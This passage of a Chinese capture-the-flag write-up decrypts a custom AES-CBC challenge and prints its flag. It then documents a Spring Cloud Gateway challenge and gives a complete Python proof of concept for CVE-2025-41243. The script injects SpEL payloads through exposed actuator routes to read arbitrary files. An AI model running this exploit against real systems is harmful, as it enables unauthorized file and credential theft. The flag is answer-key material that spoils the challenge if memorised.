# CBC IV，16 字节
# 如果程序里初始 src_ 是 0，大概率就是全 0 IV
IV = bytes.fromhex(
    "8e1af65530c974bb2d974e1160daa73c"
)

# 密文自己填，hex 格式
CIPHERTEXT = bytes.fromhex(
    "08a76a304f8a7d64baace233c30d8e789e27ec1ae589e7b36252ea00ecf2a9c274b18754f4758095956a08dc1c6793e07cf91658ae232ac3935aa17c03294a625c90ba2ef4b482ffb145388829ed5554"
)


# =========================
# AES 基础函数
# =========================

RCON = [
    0x00,
    0x01, 0x02, 0x04, 0x08,
    0x10, 0x20, 0x40, 0x80,
    0x1B, 0x36
]


def build_inv_sbox(sbox):
    inv = [0] * 256
    for i, v in enumerate(sbox):
        inv[v] = i
    return inv


def xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def gmul(a, b):
    res = 0
    for _ in range(8):
        if b & 1:
            res ^= a
        high = a & 0x80
        a = (a << 1) & 0xff
        if high:
            a ^= 0x1b
        b >>= 1
    return res


def key_expansion(key, sbox):
    assert len(key) == 16

    w = list(key)

    for i in range(4, 44):
        temp = w[(i - 1) * 4:i * 4]

        if i % 4 == 0:
            # RotWord
            temp = temp[1:] + temp[:1]

            # SubWord
            temp = [sbox[x] for x in temp]

            # Rcon
            temp[0] ^= RCON[i // 4]

        prev = w[(i - 4) * 4:(i - 3) * 4]
        w.extend([prev[j] ^ temp[j] for j in range(4)])

    return w


def bytes_to_state(block):
    # 和常规 AES 一样，按列填充
    return [
        [block[0], block[4], block[8],  block[12]],
        [block[1], block[5], block[9],  block[13]],
        [block[2], block[6], block[10], block[14]],
        [block[3], block[7], block[11], block[15]],
    ]


def state_to_bytes(s):
    return bytes([
        s[0][0], s[1][0], s[2][0], s[3][0],
        s[0][1], s[1][1], s[2][1], s[3][1],
        s[0][2], s[1][2], s[2][2], s[3][2],
        s[0][3], s[1][3], s[2][3], s[3][3],
    ])


def add_round_key(s, round_keys, round_id):
    base = round_id * 16
    rk = round_keys[base:base + 16]

    for c in range(4):
        for r in range(4):
            s[r][c] ^= rk[c * 4 + r]


def inv_sub_bytes(s, inv_sbox):
    for r in range(4):
        for c in range(4):
            s[r][c] = inv_sbox[s[r][c]]


SHIFT = [0, 3, 1, 2]

def inv_shift_rows(s):
    for r in range(1, 4):
        sh = SHIFT[r] & 3
        s[r] = s[r][-sh:] + s[r][:-sh]

def inv_mix_columns(s):
    for c in range(4):
        a0 = s[0][c]
        a1 = s[1][c]
        a2 = s[2][c]
        a3 = s[3][c]

        s[0][c] = gmul(a0, 14) ^ gmul(a1, 11) ^ gmul(a2, 13) ^ gmul(a3, 9)
        s[1][c] = gmul(a0, 9)  ^ gmul(a1, 14) ^ gmul(a2, 11) ^ gmul(a3, 13)
        s[2][c] = gmul(a0, 13) ^ gmul(a1, 9)  ^ gmul(a2, 14) ^ gmul(a3, 11)
        s[3][c] = gmul(a0, 11) ^ gmul(a1, 13) ^ gmul(a2, 9)  ^ gmul(a3, 14)


def aes_decrypt_block(block, round_keys, inv_sbox):
    assert len(block) == 16

    s = bytes_to_state(block)

    add_round_key(s, round_keys, 10)

    for round_id in range(9, 0, -1):
        inv_shift_rows(s)
        inv_sub_bytes(s, inv_sbox)
        add_round_key(s, round_keys, round_id)
        inv_mix_columns(s)

    inv_shift_rows(s)
    inv_sub_bytes(s, inv_sbox)
    add_round_key(s, round_keys, 0)

    return state_to_bytes(s)


def pkcs7_unpad(data):
    if not data:
        return data

    pad = data[-1]
    if pad < 1 or pad > 16:
        raise ValueError("PKCS#7 padding 错误")

    if data[-pad:] != bytes([pad]) * pad:
        raise ValueError("PKCS#7 padding 校验失败")

    return data[:-pad]


def aes_cbc_decrypt(ciphertext, key, iv, sbox):
    assert len(key) == 16
    assert len(iv) == 16
    assert len(ciphertext) % 16 == 0

    inv_sbox = build_inv_sbox(sbox)
    round_keys = key_expansion(key, sbox)

    plaintext = b""
    prev = iv

    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i + 16]
        dec = aes_decrypt_block(block, round_keys, inv_sbox)
        plaintext += xor_bytes(dec, prev)
        prev = block

    return pkcs7_unpad(plaintext)


# =========================
# 主逻辑
# =========================

if __name__ == "__main__":

    plaintext = aes_cbc_decrypt(CIPHERTEXT, KEY, IV, SBOX)

    print("[+] plaintext bytes:")
    print(plaintext)

    print("[+] plaintext hex:")
    print(plaintext.hex())

    try:
        print("[+] plaintext string:")
        print(plaintext.decode())
    except UnicodeDecodeError:
        print("[!] plaintext 不是标准 UTF-8 字符串")
```

![image](https://xz.aliyun.com/api/v2/files/4743ba0b-4074-33b8-b888-d751df68fe96)

### flag

`flag{F1n@1ly_Y0u_G0t_Th1s_f1ag_and_f1nd_7h3_TRUTH_D0_Y0u_L1k3_1t?}`

# app.jar Spring Cloud Gateway 表达式注入

说是从内网拖出来的.

解压jar包即可,可以看到很明显的未授权配置设置.

![image](https://xz.aliyun.com/api/v2/files/48adaae9-1b40-3236-b1ca-24a633de4297)

看一眼依赖,都比较新,看起来是没啥RCE的链,大手子有原生RCE了也可教教~

```xml
    <properties>
        <java.version>17</java.version>
        <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
        <project.reporting.outputEncoding>UTF-8</project.reporting.outputEncoding>
        <spring-boot.version>3.5.6</spring-boot.version>
        <spring-cloud.version>2025.0.0</spring-cloud.version>
    </properties>
```

关注过CVE的都知道去年有个`CVE-2025-41243`,可以实现任意文件读取和Dos利用,但是RCE似乎得配合h2那些能通过修改配置的依赖进行组合利用,原生RCE 暂未发现,也可用ai挖挖一些恶意bean,应该还是能组合出一些玩法的.

刚好符合这个漏洞的版本,以及漏洞环境设置.那么就可以实现任意文件读取.

但是本题好像给了个`/analyze`接口去原生反序列化,没懂怎么打,难道是想让选手去绕`"X-Token"`吗?

但是原生反序列化也需要对应的依赖,没懂…

给出任意文件读取的poc:

```python
import requests
import sys
import time

TARGET = "http://localhost:8092"
FILE_TO_READ = "D:/flag.txt"
FILE_READ_ENDPOINT = "/fileRead"

ROUTES_URL = f"{TARGET}/actuator/gateway/routes"
REFRESH_URL = f"{TARGET}/actuator/gateway/refresh"
HEADERS = {"Content-Type": "application/json"}

PAYLOADS = [
    {
        "id": "disableRestriction",
        "desc": "disable restrictive-property-accessor",
        "body": {
            "predicates": [{"name": "Path", "args": {"pattern": "/dead1"}}],
            "filters": [{
                "name": "AddResponseHeader",
                "args": {
                    "name": "Result",
                    "value": "#{@systemProperties['spring.cloud.gateway.server.webflux.restrictive-property-accessor.enabled']='false'}"
                }
            }],
            "uri": "http://127.0.0.1:8092",
            "order": 0
        }
    },
    {
        "id": "rewriteLocation",
        "desc": "rewrite resource location to file:/",
        "body": {
            "predicates": [{"name": "Path", "args": {"pattern": "/dead2"}}],
            "filters": [{
                "name": "AddResponseHeader",
                "args": {
                    "name": "Result",
                    "value": "#{@resourceHandlerMapping.urlMap['/webjars/**'].locationValues[0]='file:/'}"
                }
            }],
            "uri": "http://127.0.0.1:8092",
            "order": 0
        }
    },
    {
        "id": "reinitHandler",
        "desc": "reinitialize resource handler",
        "body": {
            "predicates": [{"name": "Path", "args": {"pattern": "/dead3"}}],
            "filters": [{
                "name": "AddResponseHeader",
                "args": {
                    "name": "Result",
                    "value": "#{@resourceHandlerMapping.urlMap['/webjars/**'].afterPropertiesSet ?: 'ok'}"
                }
            }],
            "uri": "http://127.0.0.1:8092",
            "order": 0
        }
    },
]

ROUTE_IDS = [p["id"] for p in PAYLOADS]


def banner():
    print(r"""
  +-------------------------------------------------------+
  |  Spring Cloud Gateway Actuator - Arbitrary File Read  |
  |  SpEL Injection via /actuator/gateway/routes          |
  +-------------------------------------------------------+
    """)


def check_target():
    print("[*] checking target endpoint ...")
    try:
        r = requests.get(ROUTES_URL, timeout=5)
        if r.status_code == 200:
            print(f"[+] reachable: {ROUTES_URL}")
            return True
        else:
            print(f"[-] unexpected status: {r.status_code}")
            return False
    except requests.RequestException as e:
        print(f"[-] connection failed: {e}")
        return False


def inject_routes():
    print("\n[*] injecting malicious routes ...")
    for i, payload in enumerate(PAYLOADS, 1):
        rid = payload["id"]
        url = f"{ROUTES_URL}/{rid}"
        print(f"    [{i}/3] {payload['desc']}")
        print(f"         POST {url}")
        r = requests.post(url, json=payload["body"], headers=HEADERS, timeout=10)
        if r.status_code == 201:
            print(f"         [+] route '{rid}' created (201)")
        else:
            print(f"         [!] status: {r.status_code} | {r.text[:200]}")
    print("[+] all routes injected")


def refresh():
    print("\n[*] refreshing gateway routes ...")
    print(f"    POST {REFRESH_URL}")
    r = requests.post(REFRESH_URL, timeout=10)
    if r.status_code == 200:
        print("[+] refresh success, SpEL expressions evaluated")
    else:
        print(f"[!] refresh status: {r.status_code}")
    time.sleep(1)


def verify():
    print("\n[*] verifying injected routes ...")
    r = requests.get(ROUTES_URL, timeout=5)
    routes = r.json()
    found = [rt for rt in routes if rt.get("route_id", "") in ROUTE_IDS]
    if found:
        print(f"[+] found {len(found)} injected route(s):")
        for rt in found:
            print(f"    - {rt.get('route_id')}")
    else:
        print("[-] no injected routes found")
    return len(found) > 0


def file_read(file_path):
    read_url = f"{TARGET}/webjars/{file_path}"
    print(f"\n[*] reading file: {file_path}")
    print(f"    GET {read_url}")
    r = requests.get(read_url, timeout=10)
    if r.status_code == 200:
        print(f"[+] file read success! status: {r.status_code}")
        print("=" * 55)
        print(r.text)
        print("=" * 55)
        return True
    else:
        print(f"[-] file read failed, status: {r.status_code}")
        if r.text:
            print(f"    response: {r.text[:300]}")
        return False


def cleanup():
    print("\n[*] cleaning up routes ...")
    for rid in ROUTE_IDS:
        url = f"{ROUTES_URL}/{rid}"
        r = requests.delete(url, timeout=5)
        if r.status_code == 200:
            print(f"    [+] deleted: {rid}")
        else:
            print(f"    [!] delete '{rid}' status: {r.status_code}")
    requests.post(REFRESH_URL, timeout=5)
    print("[+] cleanup done")


def main():
    banner()

    file_path = FILE_TO_READ
    if len(sys.argv) > 1:
        file_path = sys.argv[1]

    print(f"[*] target: {TARGET}")
    print(f"[*] file:   {file_path}")

    if not check_target():
        sys.exit(1)

    inject_routes()
    refresh()
    verify()
    success = file_read(file_path)

    try:
        choice = input("\n[?] cleanup injected routes? (y/n): ").strip().lower()
        if choice == "y":
            cleanup()
        else:
            print("[*] skipped cleanup")
    except KeyboardInterrupt:
        print("\n[*] interrupted, skipping cleanup")

    if success:
        print("\n[+] exploit success!")
    else:
        print("\n[-] exploit failed, check target environment")


if __name__ == "__main__":
    main()
```

没具体打到内网环境,信息缺失,也不知道要读啥凭据还是啥东东~就这样吧

## 参考

[深入CVE-2025-41243： Spring Cloud Gateway SpEL 从任意属性访问到任意文件下载-先知社区](https://xz.aliyun.com/news/19087)

END

[![image](/images/default-avatar.png)

Eviden](/users/153436)

0文章

0粉丝

+ 关注[私信](/notifications)

